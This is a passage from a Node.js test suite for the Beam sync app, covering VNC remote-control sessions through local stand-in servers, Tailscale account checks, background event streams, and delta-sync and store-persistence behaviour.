    assert.deepEqual((await piEv.wait('rc-end', d => d.id === id, 2000)).data, { id, reason: 'stopped', from: 'rclaptop001', by: 'Robin Laptop' });
    await waitFor(() => host.ended, 3000);
    assert.equal(host.closed?.code, 1000);

    // The computer can't share its screen: why, in its words, reaches the viewer.
    r = await start(laptop, 'rcpi0000123', 'vnc');
    const id2 = r.json.id;
    await piEv.wait('rc-request', d => d.id === id2, 1000);
    const viewer2 = await wsOpen(s.port, `/api/rc/sessions/${id2}/vnc`, laptop);
    assert.equal((await rc('POST', `sessions/${id2}/end`, pi, { reason: 'failed', detail: 'wayvnc isn\'t installed (sudo apt install wayvnc)' })).status, 204);
    const end2 = (await lapEv.wait('rc-end', d => d.id === id2, 2000)).data;
    assert.deepEqual([end2.reason, end2.detail], ['failed', 'wayvnc isn\'t installed (sudo apt install wayvnc)']);
    await waitFor(() => viewer2.ended, 3000);
    assert.equal(viewer2.closed?.code, 4000);

    // The computer never joins: over after the wait (4 s here).
    r = await start(laptop, 'rcpi0000123', 'vnc');
    const id3 = r.json.id;
    const viewer3 = await wsOpen(s.port, `/api/rc/sessions/${id3}/vnc`, laptop);
    const end3 = (await lapEv.wait('rc-end', d => d.id === id3, 8000)).data;
    assert.deepEqual([end3.reason, end3.detail], ['failed', 'the computer didn\'t join']);
    await waitFor(() => viewer3.ended, 3000);

    // Remote control turned off at the computer: its session ends (revoked), both sides closed.
    r = await start(laptop, 'rcpi0000123', 'vnc');
    const id4 = r.json.id;
    const viewer4 = await wsOpen(s.port, `/api/rc/sessions/${id4}/vnc`, laptop);
    await rc('POST', `sessions/${id4}/lease`, pi);
    const host4 = await wsOpen(s.port, `/api/rc/sessions/${id4}/vnc`, pi);
    assert.equal(host4.status, 101);
    await status(pi, { remoteControl: false });
    assert.equal((await lapEv.wait('rc-end', d => d.id === id4, 2000)).data.reason, 'revoked');
    await waitFor(() => viewer4.ended && host4.ended, 3000);
    assert.equal((await dev('rcpi0000123')).can.remoteControl, false);

    assert.match(s.out, /Desk Pi's remote control is tied to its Beam app on/);
    assert.match(s.out, /Robin Laptop asked to control Desk Pi/);
    assert.match(s.out, /Robin Laptop stopped controlling Desk Pi after \d+ s \(stopped, by Robin Laptop\)/);
    assert.match(s.out, /request to control Desk Pi ended \(failed, by Desk Pi: wayvnc isn't installed/);
    for (const e of [piEv, lapEv]) e.close();
  } finally { await t.stop(); }
});

// The agent end to end: `beam control on`, then a session through the real agent, with a Node.js script standing in for
// wayvnc (on Windows its socket is a named pipe). Never a real VNC server, clipboard or notification here.
test('1.23 Control for a Linux computer: Beam for Linux 1.2’s agent (beam control on, wayvnc on its private socket, its end of the relay, turned off from another device)', async () => {
  const t = await rcSetup('vncagent');
  const runs = [];
  try {
    const { s, laptop, rc } = t;
    const home = homeDir('vncagent');
    const root = path.join(TMP, 'vnc-root');
    fs.rmSync(root, { recursive: true, force: true });
    for (const [f, text] of Object.entries({
      'etc/os-release': 'PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\nID=debian\n',
      'etc/machine-id': '00112233445566778899aabbccddeeff\n',
      'etc/default/keyboard': 'XKBMODEL="pc105"\nXKBLAYOUT="gb"\nXKBVARIANT=""\nXKBOPTIONS=""\n',
      'usr/share/wayland-sessions/labwc.desktop': '[Desktop Entry]\nName=labwc\n',
    })) {
      fs.mkdirSync(path.dirname(path.join(root, f)), { recursive: true });
      fs.writeFileSync(path.join(root, f), text);
    }
    const installed = path.join(home, '.local', 'share', 'beam', 'beam.js');
    fs.mkdirSync(path.dirname(installed), { recursive: true });
    fs.writeFileSync(path.join(path.dirname(installed), 'package.json'), '{ "type": "commonjs" }\n');
    fs.copyFileSync(path.join(ROOT, 'cli', 'beam.js'), installed);
    let r = await cli(['setup', `http://127.0.0.1:${s.port}/?key=${t.K}`, '--name', 'Desk Pi'], { home, env: { BEAM_APP: 'linux' } });
    assert.equal(r.code, 0, r.out);
    const id = cliConfig(home).deviceId;
    // wayvnc's stand-in: says what it was started with, then speaks first on each connection and echoes the rest.
    const stub = path.join(TMP, 'vnc-wayvnc.js');
    const stubArgs = path.join(TMP, 'vnc-wayvnc-args.txt');
    fs.rmSync(stubArgs, { force: true });
    fs.writeFileSync(stub, `const fs = require('fs'); const net = require('net');
const args = process.argv.slice(2);
process.on('uncaughtException', e => { fs.appendFileSync(${JSON.stringify(stubArgs)}, 'ERROR ' + e.message + '\\n'); process.exit(1); });
fs.appendFileSync(${JSON.stringify(stubArgs)}, JSON.stringify(args) + '\\n');
const at = args[args.indexOf('-u') + 1];
net.createServer(c => { c.on('error', () => {}); c.write('RFB 003.008\\n'); c.on('data', d => c.write(d)); }).listen(at);
`);
    // (Beam for Linux 1.3.1) tailscale's stand-in: this computer and the laptop are one Tailscale account's (7), the
    // desktop another's (9); an address it doesn't know: no answer.
    const tsStub = path.join(TMP, 'vnc-tailscale.js');
    fs.writeFileSync(tsStub, `const a = process.argv.slice(2);
const users = { ${JSON.stringify(RC_NET.laptop.ip4)}: 7, ${JSON.stringify(RC_NET.pc.ip4)}: 9 };
if (a[0] === 'status') console.log(JSON.stringify({ Self: { UserID: 7 } }));
else if (a[0] === 'whois' && users[a[2]] !== undefined) console.log(JSON.stringify({ Node: { User: users[a[2]] }, UserProfile: { ID: users[a[2]] } }));
else process.exit(1);
`);
    const runDir = path.join(TMP, 'vnc-run');
    fs.rmSync(runDir, { recursive: true, force: true });
    fs.mkdirSync(runDir);
    const pipe = IS_WIN ? `\\\\.\\pipe\\beam-test-vnc-${process.pid}` : null;
    const env = {
      BEAM_TEST_LINUX_ROOT: root, BEAM_TEST_THROTTLED: 'throttled=0x0', WAYLAND_DISPLAY: 'wayland-test', XDG_RUNTIME_DIR: runDir,
      BEAM_TEST_WAYVNC_IDLE: '300', BEAM_TEST_AGENT_PAUSE: '100', ...(pipe && { BEAM_TEST_VNC_SOCKET: pipe }),
    };
    // Not without wayvnc; with it, on.
    r = await cli(['control', 'on'], { home, env });
    assert.equal(r.code, 1);
    assert.match(r.out, /not turned on: wayvnc isn't installed \(sudo apt install wayvnc\)/);
    r = await cli(['control', 'on'], { home, env: { ...env, BEAM_TEST_WAYVNC: stub } });
    assert.equal(r.code, 0, r.out);
    assert.match(r.out, /Remote control of this computer is on/);
    assert.equal(cliConfig(home).remoteControl, true);
    const dev = async () => (await s.req('GET', '/api/devices', { headers: laptop })).json.devices.find(d => d.id === id);
    const agentEnv = cleanEnv({ HOME: home, USERPROFILE: home, XDG_STATE_HOME: path.join(home, '.local', 'state'), BEAM_TEST_WAYVNC: stub, BEAM_TEST_TAILSCALE: tsStub, ...env });
    const child = spawn(process.execPath, [installed, 'agent', '--no-copy', '--no-notify'], { env: agentEnv, stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true });
    children.add(child);
    const agent = { child, out: '', exited: new Promise(resolve => child.on('exit', code => { children.delete(child); resolve(code); })) };
    child.stdout.on('data', d => { agent.out += d; });
    child.stderr.on('data', d => { agent.out += d; });
    runs.push(agent);
    await waitFor(() => /\bConnected\b/.test(agent.out), 15000);
    await waitFor(async () => (await dev())?.can?.remoteControl === true, 15000);
    assert.equal((await dev()).status.remoteControl, true, 'the agent says so too');

    // A session through the agent: wayvnc starts, and the viewer talks to it through Beam.
    r = await rc('POST', 'sessions', laptop, { device: id, kind: 'vnc' });
    assert.equal(r.status, 201, r.body);
    const session = r.json.id;
    const viewer = await wsOpen(s.port, `/api/rc/sessions/${session}/vnc`, laptop);
    assert.equal(viewer.status, 101);
    await waitFor(() => viewer.data.toString() === 'RFB 003.008\n', 10000).catch(() => {
      throw new Error(`no greeting; wayvnc's stand-in: ${(fs.existsSync(stubArgs) ? fs.readFileSync(stubArgs, 'utf8') : 'not started').replace(/\n/g, ' | ')} || the agent: ${agent.out.replace(/\n/g, ' | ')}`);
    });
    viewer.send('hello Pi');
    await waitFor(() => viewer.data.toString() === 'RFB 003.008\nhello Pi', 5000);
    const started = JSON.parse(fs.readFileSync(stubArgs, 'utf8').trim().split('\n')[0]);
    assert.deepEqual(started.slice(0, 3), ['--render-cursor', `--socket=${path.join(runDir, 'beam', 'wayvncctl')}`, '--keyboard=gb']);
    assert.deepEqual(started.slice(3), ['-u', pipe || path.join(runDir, 'beam', 'vnc.sock')]);
    if (!IS_WIN) assert.equal(fs.statSync(path.join(runDir, 'beam')).mode & 0o777, 0o700, 'its socket in a folder only this user opens');
    assert.equal((await rc('GET', 'sessions', laptop)).json.sessions.find(x => x.id === session).state, 'live');
    assert.match(agent.out, /Robin Laptop asked to control this computer/);
    assert.match(agent.out, /Started wayvnc for remote control \(keyboard gb\)/);
    assert.match(agent.out, /Robin Laptop is controlling this computer/);
    // The viewer leaves: the agent lets go, and wayvnc stops when no one is left (300 ms here, a minute for real).
    viewer.close();
    await waitFor(() => /Robin Laptop stopped controlling this computer/.test(agent.out), 5000);
    await waitFor(() => /Stopped wayvnc \(no one is controlling this computer\)/.test(agent.out), 5000);

    // (1.3.1, security review L-4) A viewer whose Tailscale address is another account's, though the server let it
    // start: the computer itself declines, and says why.
    r = await rc('POST', 'sessions', t.pc, { device: id, kind: 'vnc' });
    assert.equal(r.status, 201, r.body);
    const other = r.json.id;
    await waitFor(() => /Didn't share this computer's screen with Desktop: the viewer is on another Tailscale account than this computer/.test(agent.out), 10000);
    await waitFor(async () => !(await rc('GET', 'sessions', laptop)).json.sessions.some(x => x.id === other), 5000);
    await waitFor(() => /request to control Desk Pi ended \(declined, by Desk Pi: the viewer is on another Tailscale account than this computer\)/.test(s.out), 5000);

    // Turned off from another device: off at the computer too (only someone there turns it on again).
    assert.equal((await rc('POST', 'disable', laptop, { device: id })).status, 202);
    // (read while the agent may be writing it: a half-written file is "not yet")
    await waitFor(() => { try { return cliConfig(home).remoteControl === false; } catch { return false; } }, 5000);
    await waitFor(async () => (await dev()).can.remoteControl === false && (await dev()).status.remoteControl === false, 5000);
    assert.match(agent.out, /Robin Laptop turned remote control of this computer off/);
    r = await cli(['control'], { home, env });
    assert.match(r.out, /Remote control of this computer is off/);

    // (Beam 1.27.1 + Beam for Linux 1.4, the user 2026-10-21: "it can be a per device setting in the app gui settings
    // on that device") The switch in Beam's window on this computer: its page is this computer's sign-in, and the agent
    // does what `beam control on` does. Another device's sign-in can't; the status says when it can't be on.
    const { key } = cliConfig(home);
    const windowPage = { Authorization: `Bearer ${key}`, 'X-Beam-Device-Id': id, 'X-Beam-Device': 'Chromium on deskpi', 'X-Beam-Platform': 'web' };
    const flip = (on, headers = windowPage) => s.req('PUT', '/api/devices/me/control', { headers: { ...headers, 'Content-Type': 'application/json' }, body: JSON.stringify({ on }) });
    r = await flip(true, laptop);
    assert.equal(r.status, 400, 'not from another device (Robin Laptop is a PC: its own switch is in its app)');
    assert.equal((await dev()).status.controlProblem, undefined, 'the agent says nothing is in the way (wayvnc is there)');
    r = await flip(true);
    assert.deepEqual([r.status, r.json], [202, { on: true }]);
    await waitFor(() => { try { return cliConfig(home).remoteControl === true; } catch { return false; } }, 5000);
    await waitFor(async () => (await dev()).status.remoteControl === true, 5000);
    assert.match(agent.out, /Remote control of this computer turned on in Beam's window here/);
    r = await flip(false);
    assert.equal(r.status, 202);
    await waitFor(async () => (await dev()).status.remoteControl === false, 5000);

    // (Beam for Linux 1.4, the user's older Pi: bullseye, X11, no wayvnc) An X11 desktop: x11vnc, on the same private
    // socket with no network port; without it, the status says what to install, and the switch leaves it off.
    agent.child.kill();
    await agent.exited;
    const x11Stub = path.join(TMP, 'vnc-x11vnc.js');
    const x11Args = path.join(TMP, 'vnc-x11vnc-args.txt');
    fs.rmSync(x11Args, { force: true });
    fs.writeFileSync(x11Stub, `const fs = require('fs'); const net = require('net');
const args = process.argv.slice(2);
fs.appendFileSync(${JSON.stringify(x11Args)}, JSON.stringify(args) + '\\n');
net.createServer(c => { c.on('error', () => {}); c.write('RFB 003.008\\n'); c.on('data', d => c.write(d)); }).listen(args[args.indexOf('-unixsock') + 1]);
`);
    const x11Env = { ...env, DISPLAY: ':0' };
    delete x11Env.WAYLAND_DISPLAY;
    const startAgent = async extra => {
      const c = spawn(process.execPath, [installed, 'agent', '--no-copy', '--no-notify'], { env: cleanEnv({ HOME: home, USERPROFILE: home, XDG_STATE_HOME: path.join(home, '.local', 'state'), BEAM_TEST_TAILSCALE: tsStub, ...x11Env, ...extra }), stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true });
      children.add(c);
      const a = { child: c, out: '', exited: new Promise(resolve => c.on('exit', code => { children.delete(c); resolve(code); })) };
      c.stdout.on('data', d => { a.out += d; });
      c.stderr.on('data', d => { a.out += d; });
      runs.push(a);
      await waitFor(() => /\bConnected\b/.test(a.out), 15000);
      return a;
    };
    let x11 = await startAgent({});
    await waitFor(async () => /x11vnc isn't installed \(this desktop runs on X11: sudo apt install x11vnc\)/.test((await dev()).status.controlProblem || ''), 10000)
      .catch(async () => { throw new Error(`no controlProblem: ${JSON.stringify((await dev()).status)} || the agent: ${x11.out.replace(/\n/g, ' | ')}`); });
    assert.equal((await flip(true)).status, 202);
    await waitFor(() => /Remote control of this computer can't be turned on: x11vnc isn't installed/.test(x11.out), 5000);
    assert.equal(cliConfig(home).remoteControl, false, 'left off');
    r = await cli(['control', 'on'], { home, env: x11Env });
    assert.match(r.out, /not turned on: x11vnc isn't installed \(this desktop runs on X11: sudo apt install x11vnc\)/);
    x11.child.kill();
    await x11.exited;
    x11 = await startAgent({ BEAM_TEST_X11VNC: x11Stub });
    await waitFor(async () => (await dev()).status.controlProblem === undefined, 10000);
    assert.equal((await flip(true)).status, 202);
    await waitFor(async () => (await dev()).can.remoteControl === true, 10000);
    r = await rc('POST', 'sessions', laptop, { device: id, kind: 'vnc' });
    assert.equal(r.status, 201, r.body);
    const x11Session = r.json.id;
    const x11Viewer = await wsOpen(s.port, `/api/rc/sessions/${x11Session}/vnc`, laptop);
    await waitFor(() => x11Viewer.data.toString() === 'RFB 003.008\n', 10000).catch(() => {
      throw new Error(`no greeting; x11vnc's stand-in: ${(fs.existsSync(x11Args) ? fs.readFileSync(x11Args, 'utf8') : 'not started').replace(/\n/g, ' | ')} || the agent: ${x11.out.replace(/\n/g, ' | ')}`);
    });
    assert.deepEqual(JSON.parse(fs.readFileSync(x11Args, 'utf8').trim().split('\n')[0]),
      ['-display', ':0', '-auth', 'guess', '-unixsock', pipe || path.join(runDir, 'beam', 'vnc.sock'), '-rfbport', '0', '-forever', '-shared', '-nopw', '-quiet', '-norc', '-noremote', '-nocmds', '-novncconnect'],
      'x11vnc on the private socket, no network port');
    assert.match(x11.out, /Started x11vnc for remote control \(an X11 desktop, :0\)/);
    x11Viewer.close();
    await waitFor(() => /Stopped x11vnc \(no one is controlling this computer\)/.test(x11.out), 5000);
  } finally {
    for (const run of runs) try { run.child.kill(); } catch {}
    await t.stop();
  }
});

// ---------------------------------------------------------------- 1.4 protocol additions (plan/speed.md P1–P6)

// A GET that keeps what arrived even when the server cuts the response off.
function streamGet(port, route, headers = {}) {
  return new Promise((resolve, reject) => {
    const r = http.request({ host: '127.0.0.1', port, path: route, headers, agent: false }, res => {
      const out = { status: res.statusCode, headers: res.headers, chunks: [], bytes: 0 };
      res.on('data', c => { out.chunks.push(c); out.bytes += c.length; });
      out.done = new Promise(done => res.on('close', () => done({ body: Buffer.concat(out.chunks), complete: res.complete })));
      res.on('error', () => {});
      out.abort = () => r.destroy();
      resolve(out);
    });
    r.on('error', e => (e.code === 'ECONNRESET' ? null : reject(e)));
    r.end();
  });
}

const eventIndex = (ev, name, pred = () => true) => ev.events.findIndex(e => e.event === name && pred(e.data));

test('P1: background streams get urgent events at once and hold the rest (coalesced) until the heartbeat', async () => {
  const s = await startServer('p1', 8791);
  try {
    const K = s.key;
    const v13 = { 'X-Beam-App-Version': '1.3.0' };
    // Each on its own machine: two Android apps on one machine would count as a reinstall and be merged.
    const desk = app(K, 'p1desk00001', 'Desk', 'windows', from('100.64.81.1'));
    const phone = app(K, 'p1phone0001', 'Phone', 'android', { ...v13, ...from('100.64.81.2') });
    const other = app(K, 'p1other0001', 'Other', 'android', { ...v13, ...from('100.64.81.3') });
    await s.req('GET', '/api/me', { headers: other });
    // Heartbeats run 25× faster in tests: ping=60 is 2.4 s.
    const bg = await openEvents(s.port, phone, '/api/events?mode=background&ping=60');
    const hello = (await bg.wait('hello')).data;
    assert.equal(hello.mode, 'background');
    assert.equal(hello.ping, 60);
    assert.match(hello.stream, /^[\w-]{12}$/);
    assert.ok(hello.features.includes('stream-modes') && hello.features.includes('items-since'), 'hello lists the features');
    const fg = await openEvents(s.port, desk);
    assert.deepEqual([(await fg.wait('hello')).data.mode, (await fg.wait('hello')).data.ping], ['foreground', 25]);
    const clamped = await openEvents(s.port, other, '/api/events?mode=background&ping=5');
    assert.equal((await clamped.wait('hello')).data.ping, 15, 'ping is clamped to 15–300 s');
    clamped.close();
    await sleep(500);

    // Not for the phone: held (the foreground stream has it at once).
    const notMine = await sendText(s, desk, 'for the other one', ['p1other0001']);
    await fg.wait('item', d => d.id === notMine.id, 1000);
    await s.req('PATCH', `/api/items/${notMine.id}`, { headers: json(desk), body: JSON.stringify({ pinned: true }) });
    await s.req('PATCH', `/api/items/${notMine.id}`, { headers: json(desk), body: JSON.stringify({ pinned: false }) });
    await fg.wait('update', d => d.id === notMine.id && d.pinned === false, 1000);
    await s.req('POST', '/api/devices/p1other0001/ring', { headers: json(desk), body: '{}' }); // a ring for another device
    await sleep(300);
    assert.equal(eventIndex(bg, 'item', d => d.id === notMine.id), -1, 'held');
    assert.equal(eventIndex(bg, 'ring'), -1, 'held');

    // For the phone: at once, after the held ones (order kept, updates coalesced to the latest).
    const mine = await sendText(s, desk, 'for the phone', ['p1phone0001']);
    await bg.wait('item', d => d.id === mine.id, 1000);
    const held = eventIndex(bg, 'item', d => d.id === notMine.id);
    const update = eventIndex(bg, 'update', d => d.id === notMine.id);
    assert.ok(held >= 0 && held < update && update < eventIndex(bg, 'item', d => d.id === mine.id), 'held events first, in order');
    assert.equal(bg.events.filter(e => e.event === 'update' && e.data.id === notMine.id).length, 1, 'coalesced');
    assert.equal(bg.events.find(e => e.event === 'update' && e.data.id === notMine.id).data.pinned, false, 'the latest state');
    assert.ok(eventIndex(bg, 'ring', d => d.device === 'p1other0001') >= 0);

    // Other urgent kinds: a ring for it, an alert about another device, the first event of an upload for it.
    await s.req('POST', '/api/devices/p1phone0001/ring', { headers: json(desk), body: '{}' });
    await bg.wait('ring', d => d.device === 'p1phone0001', 1000);
    await s.req('PUT', '/api/devices/me/status', { headers: json(desk), body: JSON.stringify({ battery: { level: 5, charging: false } }) });
    await bg.wait('alert', d => d.device === 'p1desk00001', 1000);
    const up = await post(s, '/api/uploads', { name: 'small.bin', size: 1000, to: ['p1phone0001'] }, desk);
    await bg.wait('upload', d => d.id === up.json.id && d.offset === 0, 1000);
    const toAll = await post(s, '/api/uploads', { name: 'all.bin', size: 1000 }, desk);
    await bg.wait('upload', d => d.id === toAll.json.id, 1000); // `to` empty: for everyone
    const toOther = await post(s, '/api/uploads', { name: 'other.bin', size: 1000, to: ['p1other0001'] }, desk);
    const fromPhone = await post(s, '/api/uploads', { name: 'mine.bin', size: 1000 }, phone);
    await s.req('PUT', `/api/uploads/${up.json.id}?offset=0`, { headers: desk, body: Buffer.alloc(400) }); // progress
    await sleep(300);
    assert.equal(eventIndex(bg, 'upload', d => d.id === toOther.json.id), -1, 'an upload for another device is held');
    assert.equal(eventIndex(bg, 'upload', d => d.id === fromPhone.json.id), -1, 'so is its own upload');
    assert.equal(eventIndex(bg, 'upload', d => d.id === up.json.id && d.offset > 0), -1, 'and progress');

    // The heartbeat: the held events go out instead of a ping.
    const pingsBefore = bg.events.filter(e => e.event === 'ping').length;
    await bg.wait('upload', d => d.id === toOther.json.id, 4000);
    assert.equal(bg.events.filter(e => e.event === 'ping').length, pingsBefore, 'data counts as the heartbeat');
    await bg.wait('ping', () => true, 4000); // nothing held any more: a plain ping next time
    for (const id of [toOther, toAll, fromPhone, up].map(r => r.json.id)) await s.req('DELETE', `/api/uploads/${id}`, { headers: desk });

    // A queue past 100 events goes out early (an urgent item empties the queue first).
    const flush = await sendText(s, desk, 'empties the queue', ['p1phone0001']);
    await bg.wait('item', d => d.id === flush.id, 1000);
    const reads = () => bg.events.filter(e => e.event === 'read').length;
    const before = reads();
    for (let i = 0; i < 101; i++) await s.req('PUT', '/api/read', { headers: json(desk), body: JSON.stringify({ conversation: 'p1other0001', ts: 1000 + i }) });
    await waitFor(() => reads() - before >= 101, 1500);
    bg.close();
    fg.close();
  } finally { await s.stop(); }
});

test('P1: poke flushes a stream, switches its mode or heartbeat, and says when to reconnect', async () => {
  const s = await startServer('p1poke', 8791);
  try {
    const K = s.key;
    const desk = app(K, 'pokedesk001', 'Desk', 'windows');
    const phone = app(K, 'pokephone01', 'Phone', 'android');
    await s.req('GET', '/api/me', { headers: desk });
    const bg = await openEvents(s.port, phone, '/api/events?mode=background');
    const { stream, ping } = (await bg.wait('hello')).data;
    assert.equal(ping, 180);
    await sleep(400);
    const held = await sendText(s, phone, 'from the phone itself');
    await sleep(300);
    assert.equal(eventIndex(bg, 'item', d => d.id === held.id), -1, 'its own item is not urgent');
    let r = await post(s, '/api/events/poke', { stream }, phone);
    assert.deepEqual(r.json, { alive: true, mode: 'background', ping: 180 });
    await bg.wait('ping', d => d.poke === true, 1000);
    assert.ok(eventIndex(bg, 'item', d => d.id === held.id) < eventIndex(bg, 'ping', d => d.poke === true), 'held events first, then the poke ping');
    // On screen: foreground without reconnecting.
    r = await post(s, '/api/events/poke', { stream, mode: 'foreground' }, phone);
    assert.deepEqual(r.json, { alive: true, mode: 'foreground', ping: 25 });
    const now = await sendText(s, phone, 'shown at once now');
    await bg.wait('item', d => d.id === now.id, 1000);
    r = await post(s, '/api/events/poke', { stream, mode: 'background', ping: 1000 }, phone);
    assert.deepEqual(r.json, { alive: true, mode: 'background', ping: 300 });
    // Someone else's stream, an unknown one, bad requests.
    assert.deepEqual((await post(s, '/api/events/poke', { stream }, desk)).json, { alive: false });
    assert.deepEqual((await post(s, '/api/events/poke', { stream: 'nosuchstream' }, phone)).json, { alive: false });
    assert.equal((await post(s, '/api/events/poke', {}, phone)).status, 400);
    assert.equal((await post(s, '/api/events/poke', { stream, mode: 'sideways' }, phone)).status, 400);
    assert.equal((await post(s, '/api/events/poke', { stream, extra: 1 }, phone)).status, 400);
    bg.close();
    await sleep(200);
    assert.deepEqual((await post(s, '/api/events/poke', { stream }, phone)).json, { alive: false }, 'a closed stream');
    // Old clients (no mode) are unchanged: foreground, pings every 25 s.
    const old = await openEvents(s.port, desk);
    const h = (await old.wait('hello')).data;
    assert.equal(h.mode, 'foreground');
    await old.wait('ping', () => true, 2000);
    old.close();
  } finally { await s.stop(); }
});

// Applies a delta to a list the way clients do: drop the deleted ids, replace or add the changed items.
function applyDelta(list, delta) {
  const map = new Map(list.map(i => [i.id, i]));
  for (const id of delta.deleted) map.delete(id);
  for (const i of delta.items) map.set(i.id, i);
  return [...map.values()];
}
const byId = list => [...list].sort((a, b) => (a.id < b.id ? -1 : 1));

test('P2: delta sync is exact: random changes by several devices, checked from random old cursors (property test)', async () => {
  let s = await startServer('p2', 8791, { env: { BEAM_MAX_ITEMS: '30' } });
  try {
    const K = s.key;
    const ids = ['p2dev000001', 'p2dev000002', 'p2dev000003', 'p2dev000004'];
    const devs = ids.map((id, i) => app(K, id, `Dev ${i}`, i % 2 ? 'android' : 'windows', from(`100.64.82.${i + 1}`)));
    for (const h of devs) await s.req('GET', '/api/me', { headers: h });
    let seed = 20260930;
    const rand = n => { seed = (seed * 1103515245 + 12345) % 2147483648; return Math.floor((seed / 2147483648) * n); };
    const pick = list => list[rand(list.length)];
    const list = async h => (await s.req('GET', '/api/items', { headers: h || pick(devs) })).json;
    const snapshots = [];
    let checks = 0;
    const check = async () => {
      const now = await list();
      assert.ok(now.items.every((it, i) => i === 0 || now.items[i - 1].ts >= it.ts), 'newest first');
      for (const snap of snapshots) {
        const d = (await s.req('GET', `/api/items?since=${encodeURIComponent(snap.cursor)}`, { headers: pick(devs) })).json;
        assert.equal(d.delta, true, 'answered exactly');
        assert.equal(d.cursor, now.cursor);
        assert.deepEqual(byId(applyDelta(snap.items, d)), byId(now.items), `delta from ${snap.cursor}`);
        const order = now.items.map(i => i.id).filter(id => d.items.some(x => x.id === id));
        assert.deepEqual(d.items.map(i => i.id), order, 'delta items newest first');
        checks++;
      }
    };
    const current = () => list(devs[0]).then(r => r.items);
    const ops = [
      async h => sendText(s, h, `short ${rand(1e6)}`, rand(2) ? [pick(ids)] : undefined),
      async h => sendText(s, h, 'long '.repeat(3500 + rand(2000))), // over 16 KB: truncated in lists
      async h => sendText(s, h, 'x'.repeat(70_000 + rand(1000))), // over 64 KB: kept in data/texts
      async h => upload(s, h, `f${rand(1e6)}.jpg`, crypto.randomBytes(100 + rand(5000)), { to: rand(2) ? [pick(ids)] : [] }),
      async h => s.req('PUT', `/api/file?name=p${rand(1e6)}.txt`, { headers: h, body: 'plain' }),
      async h => { const it = pick(await current()); if (it) await post(s, `/api/items/${it.id}/forward`, {}, h); },
      async h => { const it = pick(await current()); if (it) await s.req('POST', `/api/items/${it.id}/ack`, { headers: h }); },
      async h => { const it = pick(await current()); if (it) await s.req('POST', `/api/items/${it.id}/ack`, { headers: h }); },
      async h => { const it = pick(await current()); if (it) await s.req('PATCH', `/api/items/${it.id}`, { headers: json(h), body: JSON.stringify({ pinned: rand(2) === 1 }) }); },
      async h => {
        const it = pick((await current()).filter(i => i.mime === 'image/jpeg'));
        if (it) await s.req('PUT', `/api/items/${it.id}/thumb`, { headers: { ...h, 'Content-Type': 'image/jpeg' }, body: Buffer.concat([JPEG_HEAD, crypto.randomBytes(200)]) });
      },
      async h => { const it = pick(await current()); if (it) await s.req('DELETE', `/api/items/${it.id}`, { headers: h }); },
      async h => { const some = (await current()).filter(() => rand(3) === 0).map(i => i.id); await post(s, '/api/items/delete', { ids: some }, h); },
    ];
    for (let step = 0; step < 240; step++) {
      await ops[rand(ops.length)](pick(devs));
      if (step === 170) await s.req('DELETE', '/api/items', { headers: pick(devs) }); // everything at once
      if (rand(8) === 0) {
        const snap = await list();
        snapshots.push({ cursor: snap.cursor, items: snap.items });
        if (snapshots.length > 6) snapshots.splice(rand(snapshots.length - 1), 1);
      }
      if (step % 20 === 19) await check();
    }
    await check();
    assert.ok(checks >= 40, `checked ${checks} deltas`);

    // What was saved is what was served (items.json is written from cached per-item JSON): stop cleanly, start again.
    const served = (await list(devs[0])).items;
    await s.req('POST', '/api/admin/shutdown', { headers: { Authorization: `Bearer ${K}` } });
    await s.exited;
    s = await startServer('p2', 8791, { keep: true, env: { BEAM_MAX_ITEMS: '30' } });
    assert.deepEqual(byId((await list(devs[0])).items), byId(served), 'the same list after a restart');

    // No change: an empty delta with the same cursor.
    const snap = await list();
    const same = (await s.req('GET', `/api/items?since=${snap.cursor}`, { headers: devs[0] })).json;
    assert.deepEqual(same, { items: [], deleted: [], cursor: snap.cursor, delta: true });
    // Cursors it can't answer exactly get the full list.
    for (const bad of ['nonsense', '000000000000.1', `${snap.cursor.split('.')[0]}.999999999`, '']) {
      const r = (await s.req('GET', `/api/items?since=${encodeURIComponent(bad)}`, { headers: devs[0] })).json;
      assert.equal(r.delta, false, bad);
      assert.deepEqual(byId(r.items), byId(snap.items));
    }
    // A device merge rewrites items: older cursors get the full list.
    await s.req('GET', '/api/me', { headers: app(K, 'p2web000001', 'Web', 'web', from('100.64.77.7')) });
    await sendText(s, devs[0], 'to the browser', ['p2web000001']);
    await s.req('GET', '/api/me', { headers: app(K, 'p2app000001', 'App', 'windows', from('100.64.77.7')) });
    const merged = (await s.req('GET', `/api/items?since=${snap.cursor}`, { headers: devs[0] })).json;
    assert.equal(merged.delta, false, 'a merge since the cursor');
    assert.ok(merged.items.some(i => i.to.includes('p2app000001')));
    const after = (await s.req('GET', `/api/items?since=${merged.cursor}`, { headers: devs[0] })).json;
    assert.equal(after.delta, true, 'a cursor from after the merge is fine');
  } finally { await s.stop(); }
});

test('Store: a burst of changes is saved together; creates and deletions are on disk before their answer', async () => {
  const s = await startServer('store', 8791);
  try {
    const h = app(s.key, 'storedev001', 'Dev', 'windows');
    const b = app(s.key, 'storedev002', 'Other', 'android', from('100.64.83.2'));
    await s.req('GET', '/api/me', { headers: b });
    const file = path.join(s.data, 'items.json');
    const first = await sendText(s, h, 'on disk before the 201');
    assert.match(fs.readFileSync(file, 'utf8'), /on disk before the 201/);
    const ids = [];
    for (let i = 0; i < 10; i++) ids.push((await sendText(s, h, `burst ${i}`)).id);
    await sleep(300);
    const writes = async () => (await s.req('GET', '/api/metrics', { headers: h })).json.store.files['items.json'].writes;
    const w0 = await writes();
    await Promise.all(ids.map(id => s.req('POST', `/api/items/${id}/ack`, { headers: b })));
    for (const id of ids) await s.req('PATCH', `/api/items/${id}`, { headers: json(h), body: JSON.stringify({ pinned: true }) });
    await sleep(400);
    const w1 = await writes();
    assert.ok(w1 - w0 <= 3, `20 changes saved in ${w1 - w0} writes`);
    const onDisk = JSON.parse(fs.readFileSync(file, 'utf8'));
    for (const id of ids) {
      const it = onDisk.find(i => i.id === id);
      assert.ok(it.pinned && it.delivered.storedev002, 'every change made it');
    }
    assert.equal((await s.req('DELETE', `/api/items/${first.id}`, { headers: h })).status, 204);
    assert.doesNotMatch(fs.readFileSync(file, 'utf8'), /on disk before the 201/, 'deleted on disk before the 204');
  } finally { await s.stop(); }
});

test('P2: cursors belong to one server process: after a restart the full list comes back', async () => {
  let s = await startServer('p2restart', 8791);
  const h = app(s.key, 'p2rdev00001', 'Dev', 'android');
  await sendText(s, h, 'one');
